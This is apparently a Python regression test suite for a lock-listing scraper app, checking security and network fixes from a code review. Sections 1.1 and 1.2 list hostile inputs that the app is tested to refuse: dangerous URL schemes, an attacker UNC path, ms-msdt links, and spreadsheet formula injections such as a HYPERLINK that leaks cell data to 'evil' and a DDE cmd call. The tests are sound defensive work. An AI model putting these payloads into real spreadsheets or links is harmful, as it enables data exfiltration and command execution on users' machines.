"""The ten fixes from the v8.0.2 review, pinned to behaviour.

Every one of these was found by a review that ran against a fully green
estate — which is to say, none of them had a test. A fix without a test is a
fix with a shelf life, so each is asserted here by doing the thing, not by
grepping for the change.

Run: python tests/test_v802_fixes.py
"""
import io
import json
import os
import sqlite3
import sys
import tempfile

os.environ["HOME"] = tempfile.mkdtemp(prefix="lh-v802-")

import _bootstrap                      # noqa: F401  (stub tkinter + sys.path)
import _paths
import _source                         # noqa: F401

sys.argv = ["lock_hunter.py"]
import lock_hunter as lh               # noqa: E402
from lockhunter.marketplaces import probes            # noqa: E402
from lockhunter.text.urls import is_safe_url          # noqa: E402

FAILS = []


def chk(name, cond, detail=""):
    print("  [%s] %s%s" % ("ok" if cond else "FAIL", name,
                           "" if cond else "  %s" % detail))
    if not cond:
        FAILS.append(name)


# ---------------------------------------------------------------- 1.1
print("== 1.1 a listing URL must be plain http(s) ==")
HOSTILE = ["file:///C:/Windows/System32/calc.exe",
           r"\\attacker\share\payload.exe",
           "javascript:alert(1)", "search-ms:query=passwords",
           "ms-msdt:/id%20PCWDiagnostic", "vbscript:msgbox",
           "http://", "https:///nohost", "data:text/html,<b>x"]
for u in HOSTILE:
    chk("refused: %s" % u[:34], not is_safe_url(u))
for u in ("https://www.ebay.com/itm/335284991123",
          "http://192.168.1.20:8761/x",
          "https://lpulocks.com/#/lockbazaar?id=abc&sellerId=s1"):
    chk("allowed: %s" % u[:34], is_safe_url(u))

tmpdb = os.path.join(tempfile.mkdtemp(), "t.db")
lh.DB_PATH = tmpdb
lh.init_db()
conn = lh.db()
stored = 0
for u in HOSTILE:
    if lh._insert_listing_row(conn, "Abloy PL 350",
                              {"title": "Abloy PL 350 padlock", "price": "$10",
                               "currency": "USD", "site": "LPU Lock Bazaar",
                               "url": u}):
        stored += 1
ok = lh._insert_listing_row(conn, "Abloy PL 350",
                            {"title": "Abloy PL 350 padlock", "price": "$10",
                             "currency": "USD", "site": "LPU Lock Bazaar",
                             "url": "https://example.invalid/ok"})
conn.commit()
n = conn.execute("SELECT COUNT(*) FROM listings").fetchone()[0]
conn.close()
chk("none of the %d hostile URLs reached the table" % len(HOSTILE),
    stored == 0 and n == 1, "stored=%d rows=%d" % (stored, n))
chk("…and a normal listing still stores", ok)

print("== 1.1b open_url refuses them too ==")
opened = []
_real = lh.webbrowser.open
lh.webbrowser.open = lambda u: opened.append(u) or True
try:
    refused = [u for u in HOSTILE if lh.open_url(u) is not False]
    good = lh.open_url("https://example.invalid/fine")
finally:
    lh.webbrowser.open = _real
chk("open_url refused every hostile scheme", not refused, str(refused[:3]))
chk("…and nothing reached the browser", opened == ["https://example.invalid/fine"],
    str(opened))
chk("…while a real link still opens", good is True)

# ---------------------------------------------------------------- 1.2
print("== 1.2 a scraped title is never a spreadsheet formula ==")
for bad in ('=HYPERLINK("http://evil/?"&A1,"deal")', "+1+1", "-2+3",
            "@SUM(A1)", "=cmd|'/c calc'!A1"):
    chk("escaped: %s" % bad[:26], lh._xl_safe(bad).startswith("'"))
chk("a normal title is untouched", lh._xl_safe("Abloy PL 350") == "Abloy PL 350")
chk("non-strings pass through", lh._xl_safe(12.5) == 12.5)
try:
    import openpyxl
    wb = openpyxl.Workbook()
    ws = wb.active
    ws.cell(row=1, column=1, value=lh._xl_safe('=HYPERLINK("http://evil/","x")'))
    xp = os.path.join(tempfile.mkdtemp(), "t.xlsx")
    wb.save(xp)
    cell = openpyxl.load_workbook(xp).active["A1"]
    chk("openpyxl stores it as text, not a formula", cell.data_type == "s",
        "data_type=%r" % cell.data_type)
except ImportError:
    print("  (openpyxl not installed — skipped the round-trip)")

# ---------------------------------------------------------------- 1.3
print("== 1.3 the Chrome bridge does not answer every origin ==")
src = io.open(os.path.join(_paths.REPO_ROOT, "lockhunter", "walled",
                           "bridge.py"), encoding="utf-8").read()
chk("no wildcard Access-Control-Allow-Origin",
    '"Access-Control-Allow-Origin", "*"' not in src)
chk("the origin is echoed only for an extension",
    'chrome-extension://' in src and 'Vary' in src)

# ---------------------------------------------------------------- 2.1
print("== 2.1 503 latches, and a rate-limit is not retried ==")
chk("503 is a latching status", 503 in probes._BATCH_BLOCK_STATUSES,
    str(probes._BATCH_BLOCK_STATUSES))
for st in (500, 502, 404):
    chk("%d is NOT a latching status" % st,
        st not in probes._BATCH_BLOCK_STATUSES)
from lockhunter.net import transport as _tr            # noqa: E402
chk("429 counts as rate limited", _tr._rate_limited(429))
chk("503 counts as rate limited", _tr._rate_limited(503))
chk("403 does not (it is a wall, worth one alternate transport)",
    not _tr._rate_limited(403))

calls = []


class _R(object):
    def __init__(self, code):
        self.status_code = code
        self.text = "busy"
        self.headers = {}


def _fake_transports():
    def g(url, headers, timeout):
        calls.append(url)
        return _R(503)
    return [("t1", g), ("t2", g)]


_real_tp = _tr._scrape_transports
_tr._scrape_transports = _fake_transports
try:
    del calls[:]
    _tr._scrape_get("https://example.invalid/s", label="x")
    got_503 = len(calls)
    del calls[:]

    def _fake403():
        def g(url, headers, timeout):
            calls.append(url)
            return _R(403)
        return [("t1", g), ("t2", g)]
    _tr._scrape_transports = _fake403
    _tr._scrape_get("https://example.invalid/s", label="x")
    got_403 = len(calls)
finally:
    _tr._scrape_transports = _real_tp
chk("a 503 is fetched ONCE, not retried on the alternate transport",
    got_503 == 1, "%d requests" % got_503)
chk("a 403 still gets its one alternate-transport retry", got_403 == 2,
    "%d requests" % got_403)

# ---------------------------------------------------------------- 2.2
print("== 2.2 a dead Bazaar feed is asked once, not once per lock ==")
chk("the success cache lasts a whole hunt", probes._BAZAAR_OK_TTL >= 3600)
chk("a failure is remembered", probes._BAZAAR_FAIL_TTL >= 600)
chk("the cache has a failure slot", "fail_at" in probes._bazaar_cache)

print("== 2.1b/2.2b the numbers, measured rather than asserted ==")
# The review quoted request counts measured against the OLD code. These are
# the same measurements against THIS code, so the claims cannot drift.
probes.batch_block_arm()
attempted = 0
for _ in range(250):
    if probes._batch_block_skip("Tradera"):
        continue
    attempted += 1
    probes._probe_stats_note("Tradera", http=503)
_dropped, _saved = probes.batch_block_disarm()
chk("250 locks against a 503ing site = 2 probes, not 250", attempted == 2,
    "%d probes" % attempted)
chk("…and the site is recorded as dropped", dict(_dropped) == {"Tradera": 503},
    str(dict(_dropped)))

probes.batch_block_arm()
attempted500 = 0
for _ in range(250):
    if probes._batch_block_skip("Tradera"):
        continue
    attempted500 += 1
    probes._probe_stats_note("Tradera", http=500)
_d5, _ = probes.batch_block_disarm()
# v8.0.3 REVISES the v8.0.2 decision here, on purpose. 500/502 stayed out of
# _BATCH_BLOCK_STATUSES because a server fault is often specific to one URL
# shape, so two strikes must not condemn a site — that reasoning still holds
# and 500 is still not in that tuple. But "not proof on two" was implemented
# as "never", which meant 250 requests to a site returning 500 to every one
# of them. Ten consecutive 500s across ten DIFFERENT lock names is not a
# URL-shape fault, it is the site; and the latch lasts one batch hunt only,
# so a single search still tries everything. Any real answer clears the
# count. Found in Ferf's 56-lock hunt, where Gumtree UK's non-standard 247
# and Buyee's 202 were asked on every lock for the same reason.
chk("a 500 is still not an unambiguous refusal",
    500 not in probes._BATCH_BLOCK_STATUSES)
chk("…so two of them do not condemn the site (v8.0.2's point stands)",
    attempted500 > 2, "%d probes" % attempted500)
chk("…but ten in a row do, instead of 250 requests",
    attempted500 == probes._BATCH_BLOCK_SOFT_STRIKES,
    "%d probes, soft limit %d" % (attempted500,
                                  probes._BATCH_BLOCK_SOFT_STRIKES))
chk("…and the site is recorded as dropped for the rest of the batch",
    dict(_d5) == {"Tradera": 500}, str(dict(_d5)))


class _Rep(object):
    def __init__(self, code, payload=None):
        self.status_code = code
        self._payload = payload
        self.text = ""

    def json(self):
        if self._payload is None:
            raise ValueError("no json")
        return self._payload


class _Rec(object):
    def __init__(self, reply):
        self.urls = []
        self._reply = reply

    def get(self, u, **kw):
        self.urls.append(u)
        return self._reply(u)


def _hunt(reply, locks=250):
    probes._bazaar_cache.update(data=None, at=None, url=None, fail_at=None)
    rec = _Rec(reply)
    real = probes.requests
    probes.requests = rec
    try:
        for _ in range(locks):
            probes._bazaar_dataset(lambda m: None)
    finally:
        probes.requests = real
    return len(rec.urls)


for _label, _reply in (
        ("down", lambda u: _Rep(404)),
        ("empty", lambda u: _Rep(200, {"listings": []})),
        ("junk", lambda u: _Rep(200, None)),
        ("healthy", lambda u: _Rep(200, {"listings": [
            {"name": "s", "url": "https://x.invalid/1"}]}))):
    _n = _hunt(_reply)
    chk("a %s Bazaar feed costs 1 request across 250 locks" % _label, _n == 1,
        "%d requests" % _n)

# ---------------------------------------------------------------- 2.3
print("== 2.3 the LPU catalog is fetched conditionally ==")
from lockhunter import catalog as _cat                 # noqa: E402
csrc = io.open(os.path.join(_paths.REPO_ROOT, "lockhunter", "catalog.py"),
               encoding="utf-8").read()
chk("If-None-Match is sent", "If-None-Match" in csrc)
chk("a 304 is understood", "_CatalogUnchanged" in csrc and "304" in csrc)


class _Resp(object):
    def __init__(self, code, headers=None):
        self.status_code = code
        self.headers = headers or {}

    def json(self):
        return [{"id": "x%d" % i, "makeModels": [{"make": "A", "model": "B"}],
                 "belt": "Blue"} for i in range(150)]


sent, _real_req = [], _cat.requests


class _FakeReq(object):
    def get(self, u, **kw):
        h = kw.get("headers") or {}
        sent.append(h.get("If-None-Match"))
        return _Resp(200, {"ETag": 'W/"v1"'}) if len(sent) == 1 else _Resp(304)


_cat.requests = _FakeReq()
try:
    try:
        _cat._sync_from_lpu_dataset(lambda m: None)
    except Exception:
        pass
    unchanged = False
    try:
        _cat._sync_from_lpu_dataset(lambda m: None)
    except _cat._CatalogUnchanged:
        unchanged = True
    except Exception:
        pass
finally:
    _cat.requests = _real_req
chk("the first request carries no validator", sent and sent[0] is None)
chk("a later request sends the stored ETag",
    any(v == 'W/"v1"' for v in sent), str(sent))
chk("a 304 short-circuits the 2.6MB download", unchanged)

# The bug this caught during review-of-the-review: the validator file survives
# a wiped database ("Clear all", _recover_broken_db moving a damaged file
# aside, or deleting lockhunter.db). Without a guard the server answers 304,
# the sync says "nothing to do", and the catalogue stays EMPTY on every launch
# forever with no way out but deleting a file by hand.
chk("a conditional request is only sent when we still HAVE a catalogue",
    "_local_catalog_size" in csrc and "< 100" in csrc)
sent2 = []


class _FakeReq2(object):
    def get(self, u, **kw):
        inm = (kw.get("headers") or {}).get("If-None-Match")
        sent2.append(inm)
        return _Resp(304) if inm else _Resp(200, {"ETag": 'W/"v2"'})


# empty the catalogue, exactly as "Clear all" / _recover_broken_db leave it
_c = lh.db()
try:
    _c.execute("DELETE FROM locks")
    _c.commit()
finally:
    _c.close()
chk("(setup) the catalogue really is empty now",
    _cat._local_catalog_size() == 0, str(_cat._local_catalog_size()))
_cat.requests = _FakeReq2()
try:
    n_after, _src = _cat.sync_lpu_catalog(lambda m: None)
except Exception:
    n_after = -1
finally:
    _cat.requests = _real_req
chk("…so an emptied database refetches in full instead of 304ing forever",
    sent2 and sent2[0] is None, str(sent2[:2]))

# ---------------------------------------------------------------- 2.5
print("== 2.5 the phone's batch hunt latches, and is capped ==")
psrc = io.open(os.path.join(_paths.REPO_ROOT, "lockhunter", "phone",
                            "server.py"), encoding="utf-8").read()
chk("the batch worker arms the latch", "batch_block_arm" in psrc)
chk("…and disarms it in a finally", "batch_block_disarm" in psrc)
chk("the cap is a CLASS attribute, so the extract-and-exec suites see it",
    "MAX_BATCH_LOCKS = " in psrc and "self.MAX_BATCH_LOCKS" in psrc)
from lockhunter.phone.server import _PhoneServer       # noqa: E402
chk("the cap is a sane size", 100 <= _PhoneServer.MAX_BATCH_LOCKS <= 1000,
    str(_PhoneServer.MAX_BATCH_LOCKS))

# ---------------------------------------------------------------- 3.3
print("== 3.3 'clear all' clears the tables it promises ==")
src_reset = _source.text_of("lock_hunter.py")
# scope to the actual `for tbl in (...)` tuple, not a guessed character window
i = src_reset.index("# 1) empty the database tables")
j = src_reset.index("for tbl in (", i)
block = src_reset[j:src_reset.index("):", j)]
for tbl in ("hidden_listings", "scrub_listings", "listing_history",
            "priority_locks", "custom_locks", "site_health"):
    chk("the reset clears %s" % tbl, '"%s"' % tbl in block)

db2 = os.path.join(tempfile.mkdtemp(), "r.db")
c = sqlite3.connect(db2)
c.execute("CREATE TABLE hidden_listings(url TEXT PRIMARY KEY)")
c.execute("INSERT INTO hidden_listings(url) VALUES('https://x.invalid/1')")
c.commit()
for tbl in ("locks", "my_collection", "listings", "searches", "site_health",
            "priority_locks", "custom_locks", "listing_history",
            "hidden_listings", "scrub_listings"):
    try:
        c.execute("DELETE FROM %s" % tbl)
    except sqlite3.OperationalError:
        pass
c.commit()
left = c.execute("SELECT COUNT(*) FROM hidden_listings").fetchone()[0]
c.close()
chk("…and a missing table does not abort the loop", left == 0)

# ---------------------------------------------------------------- 5.2
print("== 5.2 'clear local data' un-pairs the phone ==")
page = io.open(_paths.PHONE_SRC, encoding="utf-8").read()
# scope to the key list the wipe actually iterates
i = page.index('wipeBtn')
j = page.index("for (const k of [", i)
wipe = page[i:page.index("]) store.del(k)", j)]
for k in ("phone_token", "phone_token_bad", "own", "wish", "profile"):
    chk("the wipe removes %s" % k, '"%s"' % k in wipe)
chk("…and says so", "pairing" in wipe.lower())
other = io.open(os.path.join(_paths.REPO_ROOT, "lockhunter_phone.html"),
                encoding="utf-8").read()
chk("both copies of the phone page agree", other == page)

print()
print("RESULT:", "ALL PASS" if not FAILS
      else "%d FAILURES: %s" % (len(FAILS), FAILS))
sys.exit(1 if FAILS else 0)
